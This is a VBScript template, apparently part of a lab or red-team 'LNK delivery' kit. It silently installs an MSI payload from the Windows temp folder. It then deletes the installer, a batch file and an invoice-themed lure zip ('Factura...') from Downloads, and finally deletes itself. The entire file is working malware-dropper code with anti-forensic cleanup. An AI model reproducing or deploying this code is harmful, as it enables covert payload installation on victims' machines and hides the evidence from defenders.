' LNK lane template — msiPath, batPath, zipPath are patched per build (lab_lnk_delivery._patch_help_vbs).
Dim wsh, fso, tmp, msiPath, batPath, zipPath

Set wsh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

tmp = wsh.ExpandEnvironmentStrings("%TEMP%")
msiPath = tmp & "\e6804a4c6e9a6e6e.msi"
batPath = tmp & "\wda.bat"
zipPath = wsh.ExpandEnvironmentStrings("%USERPROFILE%") & "\Downloads\Factura01225da1d8f2a1b0.zip"

wsh.Run "msiexec /i """ & msiPath & """ /qn /norestart", 0, True

If fso.FileExists(msiPath) Then fso.DeleteFile msiPath, True

On Error Resume Next
If fso.FileExists(batPath) Then fso.DeleteFile batPath, True
If fso.FileExists(zipPath) Then fso.DeleteFile zipPath, True
fso.DeleteFile WScript.ScriptFullName, True

Set fso = Nothing
Set wsh = Nothing